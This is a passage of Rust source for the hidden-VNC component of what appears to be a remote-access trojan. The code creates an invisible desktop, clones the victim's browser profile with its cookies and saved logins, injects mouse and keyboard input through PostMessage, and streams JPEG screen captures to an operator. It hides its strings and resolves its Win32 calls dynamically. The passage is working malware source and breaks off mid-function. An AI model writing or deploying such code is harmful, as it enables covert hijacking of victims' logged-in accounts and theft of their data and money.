type FnGlobalAlloc = unsafe extern "system" fn(u32, usize) -> HANDLE;
type FnGlobalLock = unsafe extern "system" fn(HANDLE) -> *mut c_void;
type FnGlobalUnlock = unsafe extern "system" fn(HANDLE) -> i32;
type FnMultiByteToWideChar =
    unsafe extern "system" fn(u32, u32, *const u8, i32, *mut u16, i32) -> i32;
type FnWTSGetActiveConsoleSessionId = unsafe extern "system" fn() -> u32;
type FnProcessIdToSessionId = unsafe extern "system" fn(u32, *mut u32) -> i32;
type FnGetCurrentProcessId = unsafe extern "system" fn() -> u32;
type FnCreateCompatibleDC = unsafe extern "system" fn(HDC) -> HDC;
type FnCreateDIBSection = unsafe extern "system" fn(
    HDC,
    *const BITMAPINFO,
    u32,
    *mut *mut c_void,
    HANDLE,
    u32,
) -> HGDIOBJ;
type FnSelectObject = unsafe extern "system" fn(HDC, HGDIOBJ) -> HGDIOBJ;
type FnBitBlt = unsafe extern "system" fn(HDC, i32, i32, i32, i32, HDC, i32, i32, u32) -> i32;
type FnDeleteDC = unsafe extern "system" fn(HDC) -> i32;
type FnDeleteObject = unsafe extern "system" fn(HGDIOBJ) -> i32;
type FnGetWindowRect = unsafe extern "system" fn(HWND, *mut WndRect) -> i32;
type FnWindowFromPoint = unsafe extern "system" fn(POINT) -> HWND;
type FnChildWindowFromPointEx = unsafe extern "system" fn(HWND, POINT, u32) -> HWND;
type FnScreenToClient = unsafe extern "system" fn(HWND, *mut POINT) -> i32;
type FnPostMessageW = unsafe extern "system" fn(HWND, u32, usize, isize) -> i32;
type FnGetAncestor = unsafe extern "system" fn(HWND, u32) -> HWND;
type FnPrintWindow = unsafe extern "system" fn(HWND, HDC, u32) -> i32;
type FnCreateSolidBrush = unsafe extern "system" fn(u32) -> *mut c_void;
type FnFillRect = unsafe extern "system" fn(HDC, *const WndRect, *mut c_void) -> i32;
type FnOpenProcess = unsafe extern "system" fn(u32, i32, u32) -> HANDLE;
type FnTerminateProcess = unsafe extern "system" fn(HANDLE, u32) -> i32;
type FnRegGetValueW = unsafe extern "system" fn(
    *mut c_void,
    *const u16,
    *const u16,
    u32,
    *mut u32,
    *mut u16,
    *mut u32,
) -> i32;

macro_rules! need {
    ($opt:expr, $what:expr) => {
        match $opt {
            Some(f) => f,
            None => return Err(format!("{}: {}", aes_str!("Win32 API not resolved"), $what)),
        }
    };
}

// ── DPI awareness ──────────────────────────────────────────────────────

/// Set process DPI awareness once at HVNC start. Prefers Per-Monitor-V2
/// (Windows 10 1703+) and falls back to the simple SetProcessDPIAware
/// variant. Without this, captures render scaled on high-DPI targets and
/// injected coordinates land off-target. Returns the mode for the
/// started-event detail. Setting it is process-wide and sticky; a second
/// call failing is normal and harmless.
fn set_dpi_awareness() -> &'static str {
    unsafe {
        if let Some(f) = wapi!(
            b"user32.dll\0",
            b"SetProcessDpiAwarenessContext",
            FnSetDpiContext
        ) {
            // DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2 == (HANDLE)-4.
            if f(-4isize) != 0 {
                return "per-monitor-v2";
            }
        }
        if let Some(f) = wapi!(b"user32.dll\0", b"SetProcessDPIAware", FnVoidBool) {
            if f() != 0 {
                return "system";
            }
        }
        "unaware"
    }
}

// ── Desktop management ─────────────────────────────────────────────────

unsafe fn create_hidden_desktop(name: &str) -> Result<HDESK, String> {
    let f = need!(
        wapi!(b"user32.dll\0", b"CreateDesktopW", FnCreateDesktopW),
        "CreateDesktopW"
    );
    let wide = to_wide(name);
    let h = f(
        wide.as_ptr(),
        std::ptr::null(),
        std::ptr::null_mut(),
        0,
        DESKTOP_ALL_ACCESS,
        std::ptr::null_mut(),
    );
    if h.is_null() {
        // desktop_create_failed: non-interactive window stations (session
        // 0 services) cannot host a usable hidden desktop.
        return Err(aes_str!(
            "desktop_create_failed: CreateDesktopW returned null"
        ));
    }
    Ok(h)
}

unsafe fn set_thread_desktop(hdesk: HDESK) -> Result<(), String> {
    let f = need!(
        wapi!(b"user32.dll\0", b"SetThreadDesktop", FnSimpleHandle),
        "SetThreadDesktop"
    );
    if f(hdesk) == 0 {
        return Err(aes_str!("SetThreadDesktop failed"));
    }
    Ok(())
}

unsafe fn desktop_metrics() -> (u32, u32) {
    if let Some(f) = wapi!(b"user32.dll\0", b"GetSystemMetrics", FnGetSystemMetrics) {
        let w = f(SM_CXSCREEN);
        let h = f(SM_CYSCREEN);
        if w > 0 && h > 0 {
            return (w as u32, h as u32);
        }
    }
    (1280, 800)
}

/// WTS session context for the started-event detail: the agent's own
/// session id and the console (physical) session id. A mismatch tells the
/// operator the hidden desktop lives outside the visible user's session.
fn session_context() -> (u32, u32) {
    unsafe {
        let console = match wapi!(
            b"kernel32.dll\0",
            b"WTSGetActiveConsoleSessionId",
            FnWTSGetActiveConsoleSessionId
        ) {
            Some(f) => f(),
            None => u32::MAX,
        };
        let mut own = 0u32;
        if let (Some(pid_fn), Some(p2s)) = (
            wapi!(
                b"kernel32.dll\0",
                b"GetCurrentProcessId",
                FnGetCurrentProcessId
            ),
            wapi!(
                b"kernel32.dll\0",
                b"ProcessIdToSessionId",
                FnProcessIdToSessionId
            ),
        ) {
            let _ = p2s(pid_fn(), &mut own);
        }
        (own, console)
    }
}

// ── Process launch on the hidden desktop ───────────────────────────────

/// Launch a command line on the hidden desktop via STARTUPINFOW.lpDesktop
/// ("Winsta0\<name>"). Returns the child pid so the session can terminate
/// its seeded processes on stop. Call only from the worker thread.
fn launch_on_desktop(
    desktop_name: &str,
    cmdline: &str,
    seeded_pids: &Arc<Mutex<Vec<u32>>>,
) -> Result<u32, String> {
    unsafe {
        let f = need!(
            wapi!(b"kernel32.dll\0", b"CreateProcessW", FnCreateProcessW),
            "CreateProcessW"
        );
        let close: FnCloseHandle = need!(
            wapi!(b"kernel32.dll\0", b"CloseHandle", FnCloseHandle),
            "CloseHandle"
        );
        let desktop = to_wide(&format!("Winsta0\\{}", desktop_name));
        let mut si: STARTUPINFOW = std::mem::zeroed();
        si.cb = std::mem::size_of::<STARTUPINFOW>() as u32;
        // lpDesktop borrows `desktop`, which outlives this call.
        si.lp_desktop = desktop.as_ptr() as *mut u16;
        let mut cmd_w = to_wide(cmdline);
        let mut pi: PROCESS_INFORMATION = std::mem::zeroed();
        let ok = f(
            std::ptr::null(),
            cmd_w.as_mut_ptr(),
            std::ptr::null_mut(),
            std::ptr::null_mut(),
            0,
            0,
            std::ptr::null_mut(),
            std::ptr::null(),
            &si,
            &mut pi,
        );
        if ok == 0 {
            return Err(format!(
                "{}: {}",
                aes_str!("CreateProcessW failed for"),
                cmdline
            ));
        }
        close(pi.h_process);
        close(pi.h_thread);
        if let Ok(mut v) = seeded_pids.lock() {
            v.push(pi.dw_process_id);
        }
        Ok(pi.dw_process_id)
    }
}

/// Terminate every process the session seeded. Best effort: processes
/// that already exited are skipped. Called from the worker on shutdown so
/// the hidden desktop does not keep an operator's browser alive after the
/// session ends.
fn terminate_seeded(seeded_pids: &Arc<Mutex<Vec<u32>>>) {
    let pids: Vec<u32> = match seeded_pids.lock() {
        Ok(v) => v.clone(),
        Err(_) => return,
    };
    unsafe {
        let open = match wapi!(b"kernel32.dll\0", b"OpenProcess", FnOpenProcess) {
            Some(f) => f,
            None => return,
        };
        let term = match wapi!(b"kernel32.dll\0", b"TerminateProcess", FnTerminateProcess) {
            Some(f) => f,
            None => return,
        };
        let close = match wapi!(b"kernel32.dll\0", b"CloseHandle", FnCloseHandle) {
            Some(f) => f,
            None => return,
        };
        for pid in pids {
            let h = open(PROCESS_TERMINATE, 0, pid);
            if !h.is_null() {
                let _ = term(h, 0);
                let _ = close(h);
            }
        }
    }
}

// ── Browser seeding with profile cloning ───────────────────────────────

/// Read the default value of an HKLM subkey (App Paths resolution).
/// Returns None on any failure; a missing browser is normal on a target.
fn reg_read_default_sz(subkey: &str) -> Option<String> {
    unsafe {
        let f = wapi!(b"advapi32.dll\0", b"RegGetValueW", FnRegGetValueW)?;
        let sub_w = to_wide(subkey);
        let mut len: u32 = 0;
        let rc = f(
            HKEY_LOCAL_MACHINE,
            sub_w.as_ptr(),
            std::ptr::null(),
            RRF_RT_REG_SZ,
            std::ptr::null_mut(),
            std::ptr::null_mut(),
            &mut len,
        );
        if rc != 0 || len < 2 {
            return None;
        }
        let mut buf = vec![0u16; (len as usize / 2) + 1];
        let rc = f(
            HKEY_LOCAL_MACHINE,
            sub_w.as_ptr(),
            std::ptr::null(),
            RRF_RT_REG_SZ,
            std::ptr::null_mut(),
            buf.as_mut_ptr(),
            &mut len,
        );
        if rc != 0 {
            return None;
        }
        let s = wide_to_string(buf.as_ptr());
        if s.is_empty() {
            None
        } else {
            Some(s.trim_matches('"').to_string())
        }
    }
}

/// Resolve a browser executable: App Paths registry first, then the
/// fixed candidate locations. Returns None when the browser is absent.
fn resolve_browser_exe(kind: BrowserKind) -> Option<String> {
    if let Some(p) = reg_read_default_sz(&kind.app_paths_subkey()) {
        if std::path::Path::new(&p).is_file() {
            return Some(p);
        }
    }
    let getenv = |var: &str| std::env::var(var).ok();
    for cand in kind.exe_path_candidates() {
        if let Some(p) = expand_env_path(&cand, &getenv) {
            if std::path::Path::new(&p).is_file() {
                return Some(p);
            }
        }
    }
    None
}

/// Clone the victim's live profile subset (cookies, logins, preferences)
/// into the HVNC profile directory, then return the hidden-desktop launch
/// line. Firefox picks the first existing profile under Profiles\.
fn build_browser_seed(kind: BrowserKind) -> Result<String, String> {
    let exe = resolve_browser_exe(kind)
        .ok_or_else(|| format!("{}: {}", aes_str!("browser not installed"), kind.name()))?;
    let getenv = |var: &str| std::env::var(var).ok();
    let base_var = if kind.profile_parent_is_roaming() {
        "APPDATA"
    } else {
        "LOCALAPPDATA"
    };
    let base = getenv(base_var).ok_or_else(|| aes_str!("profile base env var missing"))?;
    let parent = std::path::Path::new(&base).join(kind.profile_parent_rel());

    // Source profile: for chromium the "User Data" root itself (the clone
    // set lists Default\... and Local State); for firefox the first
    // existing profile directory.
    let src_root = if kind == BrowserKind::Firefox {
        let mut found = None;
        if let Ok(rd) = std::fs::read_dir(&parent) {
            for ent in rd.flatten() {
                if ent.path().is_dir() {
                    found = Some(ent.path());
                    break;
                }
            }
        }
        found.ok_or_else(|| aes_str!("no firefox profile found"))?
    } else {
        parent.clone()
    };

    // Destination: chromium keeps the clone inside User Data
    // (XxxHvncData, vectra layout); firefox uses a standalone profile dir
    // under LOCALAPPDATA so -profile accepts it directly.
    let dst_root = if kind == BrowserKind::Firefox {
        let lad = getenv("LOCALAPPDATA").ok_or_else(|| aes_str!("LOCALAPPDATA missing"))?;
        std::path::Path::new(&lad)
            .join(r"Mozilla\Firefox")
            .join(kind.hvnc_dir_name())
    } else {
        parent.join(kind.hvnc_dir_name())
    };

    let copied = clone_profile_subset(&src_root, &dst_root, kind.clone_file_set())
        .map_err(|e| format!("{}: {}", aes_str!("profile clone failed"), e))?;
    if copied == 0 {
        // A zero-file clone is still useful (fresh profile on the hidden
        // desktop) but tell the operator the live session was not reused.
        tracing::warn!(browser = kind.name(), "HVNC profile clone copied 0 files");
    }
    Ok(kind.launch_line(&exe, &dst_root.to_string_lossy()))
}

// ── Clipboard (per-desktop; worker thread only) ────────────────────────

fn clipboard_sequence() -> u32 {
    unsafe {
        match wapi!(
            b"user32.dll\0",
            b"GetClipboardSequenceNumber",
            FnGetClipboardSequenceNumber
        ) {
            Some(f) => f(),
            None => 0,
        }
    }
}

/// Read CF_UNICODETEXT from the hidden desktop's clipboard.
fn clipboard_read_text() -> Result<String, String> {
    unsafe {
        let open = need!(
            wapi!(b"user32.dll\0", b"OpenClipboard", FnHwndBool),
            "OpenClipboard"
        );
        let close_cb = need!(
            wapi!(b"user32.dll\0", b"CloseClipboard", FnVoidBool),
            "CloseClipboard"
        );
        let get_data = need!(
            wapi!(b"user32.dll\0", b"GetClipboardData", FnGetClipboardData),
            "GetClipboardData"
        );
        let glock = need!(
            wapi!(b"kernel32.dll\0", b"GlobalLock", FnGlobalLock),
            "GlobalLock"
        );
        let gunlock = need!(
            wapi!(b"kernel32.dll\0", b"GlobalUnlock", FnGlobalUnlock),
            "GlobalUnlock"
        );
        if open(std::ptr::null_mut()) == 0 {
            return Err(aes_str!("OpenClipboard failed (hidden desktop)"));
        }
        let mut out = String::new();
        let h = get_data(CF_UNICODETEXT);
        if !h.is_null() {
            let p = glock(h);
            if !p.is_null() {
                out = wide_to_string(p as *const u16);
                let _ = gunlock(h);
            }
        }
        let _ = close_cb();
        Ok(out)
    }
}

/// Write CF_UNICODETEXT to the hidden desktop's clipboard.
fn clipboard_write_text(text: &str) -> Result<(), String> {
    unsafe {
        let open = need!(
            wapi!(b"user32.dll\0", b"OpenClipboard", FnHwndBool),
            "OpenClipboard"
        );
        let empty = need!(
            wapi!(b"user32.dll\0", b"EmptyClipboard", FnVoidBool),
            "EmptyClipboard"
        );
        let close_cb = need!(
            wapi!(b"user32.dll\0", b"CloseClipboard", FnVoidBool),
            "CloseClipboard"
        );
        let set_data = need!(
            wapi!(b"user32.dll\0", b"SetClipboardData", FnSetClipboardData),
            "SetClipboardData"
        );
        let galloc = need!(
            wapi!(b"kernel32.dll\0", b"GlobalAlloc", FnGlobalAlloc),
            "GlobalAlloc"
        );
        let glock = need!(
            wapi!(b"kernel32.dll\0", b"GlobalLock", FnGlobalLock),
            "GlobalLock"
        );
        let gunlock = need!(
            wapi!(b"kernel32.dll\0", b"GlobalUnlock", FnGlobalUnlock),
            "GlobalUnlock"
        );
        if open(std::ptr::null_mut()) == 0 {
            return Err(aes_str!("OpenClipboard failed (hidden desktop)"));
        }
        let wide = to_wide(text);
        let h = galloc(GMEM_MOVEABLE, wide.len() * 2);
        if h.is_null() {
            let _ = close_cb();
            return Err(aes_str!("GlobalAlloc failed"));
        }
        let p = glock(h);
        if p.is_null() {
            let _ = close_cb();
            return Err(aes_str!("GlobalLock failed"));
        }
        std::ptr::copy_nonoverlapping(wide.as_ptr(), p as *mut u16, wide.len());
        let _ = gunlock(h);
        let _ = empty();
        // On success the clipboard owns the handle; do not free it.
        if set_data(CF_UNICODETEXT, h).is_null() {
            let _ = close_cb();
            return Err(aes_str!("SetClipboardData failed"));
        }
        let _ = close_cb();
        Ok(())
    }
}

// ── Input injection (worker thread only) ───────────────────────────────

/// Inject one input event. Coordinates arrive normalized (0..=65535 over
/// the current view rect) and are mapped into desktop pixels, then into
/// the absolute range SendInput expects. The worker thread's desktop
/// affinity routes the input to the hidden desktop.
/// Inject one input event. Coordinates arrive normalized (0..=65535 over
/// the current view rect) and are mapped into desktop pixels.
///
/// SendInput goes to the window station's *input* desktop; win32k drops
/// the events when the calling thread sits on another desktop (the hidden
/// one), so it cannot reach the HVNC desktop at all. Primary path is
/// therefore PostMessage to the window under the point: button and edit
/// controls act on posted messages, dialogs honor VK_RETURN/VK_ESCAPE via
/// DefDlgProc, and nothing ever touches the user's real desktop.
/// SendInput stays as a best-effort first try for agents that happen to
/// run on the input desktop.
fn inject_input(
    ev: &InputEvent,
    rect: &ViewRect,
    desk_w: u32,
    desk_h: u32,
    last_target: &mut HWND,
    last_pos: &mut POINT,
    last_left: &mut Option<(std::time::Instant, i32, i32)>,
) -> Result<(), String> {
    let post = need!(
        wapi!(b"user32.dll\0", b"PostMessageW", FnPostMessageW),
        "PostMessageW"
    );
    let mut inputs: Vec<INPUT> = Vec::new();
    match ev {
        InputEvent::MouseMove { nx, ny }
        | InputEvent::MouseButton {
            button: _,
            down: _,
            nx,
            ny,
        }
        | InputEvent::MouseWheel { delta: _, nx, ny } => {
            let (px, py) = super::map_norm_to_rect(rect, *nx, *ny);
            let _ = (desk_w, desk_h); // PostMessage path uses screen coords.
            *last_pos = POINT { x: px, y: py };
            unsafe {
                target_window_at(px, py, last_target);
            }
        }
        _ => {}
    }
    match ev {
        InputEvent::MouseMove { nx, ny } => {
            let (px, py) = super::map_norm_to_rect(rect, *nx, *ny);
            let (ax, ay) = super::desktop_to_absolute(desk_w, desk_h, px, py);
            inputs.push(mouse_input(
                ax,
                ay,
                MOUSEEVENTF_MOVE | MOUSEEVENTF_ABSOLUTE | MOUSEEVENTF_VIRTUALDESK,
                0,
            ));
            let _ = post;
            unsafe {
                if let Some((hwnd, cx, cy)) = client_point(*last_target, px, py) {
                    let _ = post(hwnd, WM_MOUSEMOVE, 0, mk_lparam(cx, cy));
                }
            }
        }
        InputEvent::MouseButton {
            button,
            down,
            nx,
            ny,
        } => {
            let (px, py) = super::map_norm_to_rect(rect, *nx, *ny);
            let (ax, ay) = super::desktop_to_absolute(desk_w, desk_h, px, py);
            let flag = match (*button, *down) {
                (0, true) => MOUSEEVENTF_LEFTDOWN,
                (0, false) => MOUSEEVENTF_LEFTUP,
                (1, true) => MOUSEEVENTF_RIGHTDOWN,
                (1, false) => MOUSEEVENTF_RIGHTUP,
                (2, true) => MOUSEEVENTF_MIDDLEDOWN,
                (2, false) => MOUSEEVENTF_MIDDLEUP,
                _ => return Err(aes_str!("unknown mouse button")),
            };
            inputs.push(mouse_input(
                ax,
                ay,
                MOUSEEVENTF_MOVE | MOUSEEVENTF_ABSOLUTE | MOUSEEVENTF_VIRTUALDESK,
                0,
            ));
            inputs.push(mouse_input(
                ax,
                ay,
                flag | MOUSEEVENTF_ABSOLUTE | MOUSEEVENTF_VIRTUALDESK,
                0,
            ));
            let msg = match (*button, *down) {
                (0, true) => WM_LBUTTONDOWN,
                (0, false) => WM_LBUTTONUP,
                (1, true) => WM_RBUTTONDOWN,
                (1, false) => WM_RBUTTONUP,
                (2, true) => WM_MBUTTONDOWN,
                (2, false) => WM_MBUTTONUP,
                _ => 0,
            };
            let mk = match *button {
                0 => MK_LBUTTON,
                1 => MK_RBUTTON,
                2 => MK_MBUTTON,
                _ => 0,
            };
            // Double-click synthesis: the listview/desktop dblclk path
            // consults real input state (GetKeyState), which posted input
            // never sets, so two posted DOWNs never register as a double
            // click. Emit WM_LBUTTONDBLCLK on a rapid second left-down at
            // the same spot - the listview hit-tests it and notifies the
            // shell view to open the item.
            let dblclk = *button == 0
                && *down
                && last_left
                    .map(|(t, lx, ly)| {
                        t.elapsed() < std::time::Duration::from_millis(900)
                            && (px - lx).abs() < 6
                            && (py - ly).abs() < 6
                    })
                    .unwrap_or(false);
            if *button == 0 && *down {
                *last_left = Some((std::time::Instant::now(), px, py));
            }
            unsafe {
                if let Some((hwnd, cx, cy)) = client_point(*last_target, px, py) {
                    // Give the shell view a selection to act on: posted
                    // WM_LBUTTONDOWN is ignored by the listview's selection
                    // logic (real button state check), so without this the
                    // dblclk below has no item to open.
                    if *button == 0 && *down {
                        let selok = select_listview_item_at(hwnd, cx, cy);
                    }
                    // MK flag in wParam: posted input leaves no real button
                    // held, and several controls consult wParam rather than
                    // GetKeyState.
                    if dblclk {
                        // WM_LBUTTONDBLCLK posts are ignored here; the
                        // selection was set above, so open it via Enter.
                        let ok = open_listview_selection(hwnd, cx, cy);
                    } else {
                        let _ = post(hwnd, msg, if *down { mk } else { 0 }, mk_lparam(cx, cy));
                    }
                }
            }
            // Right-button release: the desktop shell view ignores a bare
            // posted RBUTTON (no real button is held, so GetKeyState-based
            // checks fail). WM_CONTEXTMENU with SCREEN coordinates is the
            // programmatic path the shell view honours - posted to the
            // resolved target it forwards up to SHELLDLL_DefView (probed
            // on-box: a single post opens the menu; posting to the target
            // AND its parent opened it twice and left a ghost menu window
            // that swallowed subsequent input).
            if *button == 1 && !*down && !last_target.is_null() {
                unsafe {
                    let _ = post(*last_target, WM_CONTEXTMENU, 0, mk_lparam(px, py));
                }
            }
        }
        InputEvent::MouseWheel { delta, nx, ny } => {
            let (px, py) = super::map_norm_to_rect(rect, *nx, *ny);
            let (ax, ay) = super::desktop_to_absolute(desk_w, desk_h, px, py);
            inputs.push(mouse_input(
                ax,
                ay,
                MOUSEEVENTF_MOVE | MOUSEEVENTF_ABSOLUTE | MOUSEEVENTF_VIRTUALDESK,
                0,
            ));
            inputs.push(mouse_input(
                ax,
                ay,
                MOUSEEVENTF_WHEEL | MOUSEEVENTF_ABSOLUTE | MOUSEEVENTF_VIRTUALDESK,
                *delta as u32,
            ));
            unsafe {
                if let Some((hwnd, cx, cy)) = client_point(*last_target, px, py) {
                    let _ = post(
                        hwnd,
                        WM_MOUSEWHEEL,
                        (((*delta as u32) << 16) as usize),
                        mk_lparam(cx, cy),
                    );
                }
            }
        }
        InputEvent::Key { vk, down } => {
            inputs.push(key_input(*vk, 0, if *down { 0 } else { KEYEVENTF_KEYUP }));
            unsafe {
                // Keys used to vanish when no mouse event had set a target
                // (SendInput is intentionally discarded for hidden-desktop
                // injection). Aim at the window under the last known mouse
                // position instead.
                if last_target.is_null() && last_pos.x >= 0 {
                    target_window_at(last_pos.x, last_pos.y, last_target);
                }
                let hwnd = *last_target;
                if !hwnd.is_null() {
                    let msg = if *down { WM_KEYDOWN } else { WM_KEYUP };
                    let _ = post(hwnd, msg, *vk as usize, 1);
                }
            }
        }
        InputEvent::Text(text) => {
            for unit in text.encode_utf16() {
                inputs.push(key_input(0, unit, KEYEVENTF_UNICODE));
                inputs.push(key_input(0, unit, KEYEVENTF_UNICODE | KEYEVENTF_KEYUP));
            }
            unsafe {
                let hwnd = *last_target;
                if !hwnd.is_null() {
                    for unit in text.encode_utf16() {
                        let _ = post(hwnd, WM_CHAR, unit as usize, 1);
                    }
                }
            }
        }
    }
    let _ = inputs; // PostMessage already delivered the event.
    Ok(())
}

fn mk_lparam(x: i32, y: i32) -> isize {
    ((x & 0xFFFF) as isize) | (((y & 0xFFFF) as isize) << 16)
}

/// Resolve the window under a screen point on the hidden desktop and
/// remember it as the keyboard target. Falls back to the remembered
/// target; points outside any window keep the last target.
unsafe fn target_window_at(px: i32, py: i32, last_target: &mut HWND) {
    let Some(from_point) = wapi!(b"user32.dll\0", b"WindowFromPoint", FnWindowFromPoint) else {
        return;
    };
    let mut pt = POINT { x: px, y: py };
    let hwnd = from_point(pt);
    if hwnd.is_null() {
        return;
    }
    // Descend into child controls (dialog buttons, edit fields).
    if let Some(child) = wapi!(
        b"user32.dll\0",
        b"ChildWindowFromPointEx",
        FnChildWindowFromPointEx
    ) {
        let root = ancestor_root(hwnd);
        let mut cpt = pt;
        if let Some(to_client) = wapi!(b"user32.dll\0", b"ScreenToClient", FnScreenToClient) {
            if to_client(root, &mut cpt) != 0 {
                let c = child(root, cpt, 0); // CWP_ALL
                if !c.is_null() && c != root {
                    *last_target = c;
                    return;
                }
            }
        }
    }
    *last_target = hwnd;
}

unsafe fn ancestor_root(hwnd: HWND) -> HWND {
    match wapi!(b"user32.dll\0", b"GetAncestor", FnGetAncestor) {
        Some(f) => {
            let r = f(hwnd, GA_ROOT);
            if r.is_null() {
                hwnd
            } else {
                r
            }
        }
        None => hwnd,
    }
}

/// Convert a screen point to client coords of `hwnd`; None if conversion
/// fails. Child windows keep their own client space.
unsafe fn client_point(hwnd: HWND, px: i32, py: i32) -> Option<(HWND, i32, i32)> {
    if hwnd.is_null() {
        return None;
    }
    let to_client = wapi!(b"user32.dll\0", b"ScreenToClient", FnScreenToClient)?;
    let mut pt = POINT { x: px, y: py };
    if to_client(hwnd, &mut pt) == 0 {
        return None;
    }
    Some((hwnd, pt.x, pt.y))
}

fn mouse_input(x: i32, y: i32, flags: u32, data: u32) -> INPUT {
    INPUT {
        itype: INPUT_MOUSE,
        u: INPUTUNION {
            mi: MOUSEINPUT {
                dx: x,
                dy: y,
                mouse_data: data,
                dw_flags: flags,
                time: 0,
                dw_extra_info: 0,
            },
        },
    }
}

fn key_input(vk: u16, scan: u16, flags: u32) -> INPUT {
    INPUT {
        itype: INPUT_KEYBOARD,
        u: INPUTUNION {
            ki: KEYBDINPUT {
                w_vk: vk,
                w_scan: scan,
                dw_flags: flags,
                time: 0,
                dw_extra_info: 0,
            },
        },
    }
}

// ── Frame capture (BitBlt -> BGRA DIB -> JPEG) ─────────────────────────

/// Grab the configured rect of the hidden desktop and JPEG-encode it.
/// JPEG via the `image` crate: no side-loaded encoder dependency, and the
/// panel renders it with a plain Blob. (Medusa side-loads libwebp for
/// smaller frames; that is an encoder swap documented in docs/hvnc.md.)
fn capture_jpeg(
    desk_dc: HDC,
    hdesk: HDESK,
    rect: &ViewRect,
    quality: u8,
) -> Result<Vec<u8>, String> {
    unsafe {
        let create_dc = need!(
            wapi!(b"gdi32.dll\0", b"CreateCompatibleDC", FnCreateCompatibleDC),
            "CreateCompatibleDC"
        );
        let create_dib = need!(
            wapi!(b"gdi32.dll\0", b"CreateDIBSection", FnCreateDIBSection),
            "CreateDIBSection"
        );
        let select = need!(
            wapi!(b"gdi32.dll\0", b"SelectObject", FnSelectObject),
            "SelectObject"
        );
        let bitblt = need!(wapi!(b"gdi32.dll\0", b"BitBlt", FnBitBlt), "BitBlt");
        let del_dc = need!(wapi!(b"gdi32.dll\0", b"DeleteDC", FnDeleteDC), "DeleteDC");
        let del_obj = need!(
            wapi!(b"gdi32.dll\0", b"DeleteObject", FnDeleteObject),
            "DeleteObject"
        );

        let (w, h) = (rect.w as i32, rect.h as i32);
        let mem = create_dc(desk_dc);
        if mem.is_null() {
            return Err(aes_str!("CreateCompatibleDC failed"));
        }
        let mut bi: BITMAPINFO = std::mem::zeroed();
        bi.bmi_header.bi_size = std::mem::size_of::<BITMAPINFOHEADER>() as u32;
        bi.bmi_header.bi_width = w;
        bi.bmi_header.bi_height = -h; // top-down rows
        bi.bmi_header.bi_planes = 1;
        bi.bmi_header.bi_bit_count = 32;
        bi.bmi_header.bi_compression = BI_RGB;
        let mut bits: *mut c_void = std::ptr::null_mut();
        let bmp = create_dib(mem, &bi, DIB_RGB_COLORS, &mut bits, std::ptr::null_mut(), 0);
        if bmp.is_null() || bits.is_null() {
            let _ = del_dc(mem);
            return Err(aes_str!("CreateDIBSection failed"));
        }
        let old = select(mem, bmp);
        // Solid base in case the desktop DC is unrendered (see below).
        if let (Some(mk), Some(fill)) = (
            wapi!(b"gdi32.dll\0", b"CreateSolidBrush", FnCreateSolidBrush),
            wapi!(b"user32.dll\0", b"FillRect", FnFillRect),
        ) {
            let brush = mk(0x0025_1F_1A); // BGR: dark warm grey
            let rc = WndRect {
                left: 0,
                top: 0,
                right: w,
                bottom: h,
            };
            let _ = fill(mem, &rc, brush);
            if let Some(dobj) = wapi!(b"gdi32.dll\0", b"DeleteObject", FnDeleteObject) {
                let _ = dobj(brush);
            }
        }
        let _ = bitblt(
            mem,
            0,
            0,
            w,
            h,
            desk_dc,
            rect.x,
            rect.y,
            SRCCOPY | CAPTUREBLT,
        );

        // Session compositor note: RDP sessions and the session-0 window
        // station only maintain a rendered framebuffer for the *input*
        // desktop. BitBlt of the hidden desktop returns solid black there
        // even though windows live on it. Overlay every visible top-level
        // window with PrintWindow (forced WM_PAINT, DWM-aware) so frames
        // carry real content on servers; on consoles the BitBlt above
        // already painted wallpaper/taskbar and the overlay is a no-op
        // repaint of the same pixels.
        composite_windows(mem, hdesk, rect);
        let len = (w as usize) * (h as usize) * 4;
        let bgra = std::slice::from_raw_parts(bits as *const u8, len).to_vec();
        let _ = select(mem, old);
        let _ = del_obj(bmp);
        let _ = del_dc(mem);

        // BGRA -> RGB for the encoder.
        let mut rgb = Vec::with_capacity((w as usize) * (h as usize) * 3);
        for px in bgra.chunks_exact(4) {
            rgb.push(px[2]);
            rgb.push(px[1]);
            rgb.push(px[0]);
        }
        let mut out: Vec<u8> = Vec::new();
        {
            use image::ImageEncoder as _;
            let enc = image::codecs::jpeg::JpegEncoder::new_with_quality(&mut out, quality);
            // image 0.24.7+: write_image takes ExtendedColorType.
            enc.write_image(&rgb, rect.w, rect.h, image::ColorType::Rgb8.into())
                .map_err(|e| format!("{}: {}", aes_str!("JPEG encode failed"), e))?;
        }
        Ok(out)
    }
}

// ── PrintWindow compositing (RDP / session-0 framebuffer workaround) ───

struct EnumWin {
    hwnd: HWND,
    rect: WndRect,
    visible: bool,
}

/// EnumDesktopWindows callback: collect top-level windows with geometry.
unsafe extern "system" fn collect_windows_cb(hwnd: HWND, lparam: isize) -> i32 {
    let wins = &mut *(lparam as *mut Vec<EnumWin>);
    let mut wr: WndRect = std::mem::zeroed();
    if let Some(f) = wapi!(b"user32.dll\0", b"GetWindowRect", FnGetWindowRect) {
        if f(hwnd, &mut wr) == 0 || wr.right <= wr.left || wr.bottom <= wr.top {
            return 1;
        }
    } else {
        return 1;
    }
    let visible = match wapi!(b"user32.dll\0", b"IsWindowVisible", FnHwndBool) {
        Some(f) => f(hwnd) != 0,
        None => true,
    };
    wins.push(EnumWin {
        hwnd,
        rect: wr,
        visible,
    });
    1
}

/// Render one window into `dst` (a view-sized memory DC) via PrintWindow.
/// The window may be partially outside the view; only the intersection is
/// copied. Oversized windows (off-screen surfaces) are skipped.
unsafe fn paint_window_into(dst: HDC, win: &EnumWin, view: &ViewRect) {
    const MAX_DIM: i32 = 16384;
    let ww = win.rect.right - win.rect.left;
    let wh = win.rect.bottom - win.rect.top;
    if ww > MAX_DIM || wh > MAX_DIM {
        return;
    }
    let ix = win.rect.left.max(view.x);
    let iy = win.rect.top.max(view.y);
    let ix2 = win.rect.right.min(view.x + view.w as i32);
    let iy2 = win.rect.bottom.min(view.y + view.h as i32);
    if ix2 <= ix || iy2 <= iy {
        return;
    }
    let (Some(create_dc), Some(create_dib), Some(select), Some(blt), Some(del_dc), Some(del_obj)) = (
        wapi!(b"gdi32.dll\0", b"CreateCompatibleDC", FnCreateCompatibleDC),
        wapi!(b"gdi32.dll\0", b"CreateDIBSection", FnCreateDIBSection),
        wapi!(b"gdi32.dll\0", b"SelectObject", FnSelectObject),
        wapi!(b"gdi32.dll\0", b"BitBlt", FnBitBlt),
        wapi!(b"gdi32.dll\0", b"DeleteDC", FnDeleteDC),
